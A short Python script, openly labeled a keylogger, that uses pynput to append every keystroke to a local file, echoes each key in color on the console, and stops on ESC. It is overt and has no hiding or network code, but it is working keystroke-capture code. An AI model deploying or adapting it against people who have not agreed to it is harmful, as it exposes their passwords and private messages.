from pynput import keyboard
from colorama import Fore, Style, init

init(autoreset=True)  # For colored text

log_file = "key_log.txt"

print(Fore.YELLOW + "🟡 Keylogger started. Type something... (Press ESC to stop)")
print(Fore.CYAN + f"Logging to {log_file}")

def on_press(key):
    try:
        with open(log_file, "a") as log:
            log.write(key.char)
        print(Fore.GREEN + f"Key pressed: {key.char}")
    except AttributeError:
        with open(log_file, "a") as log:
            log.write(f"[{key}]")
        print(Fore.MAGENTA + f"Special key pressed: [{key}]")

def on_release(key):
    if key == keyboard.Key.esc:
        print(Fore.RED + "🛑 Keylogger stopped.")
        return False

with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()

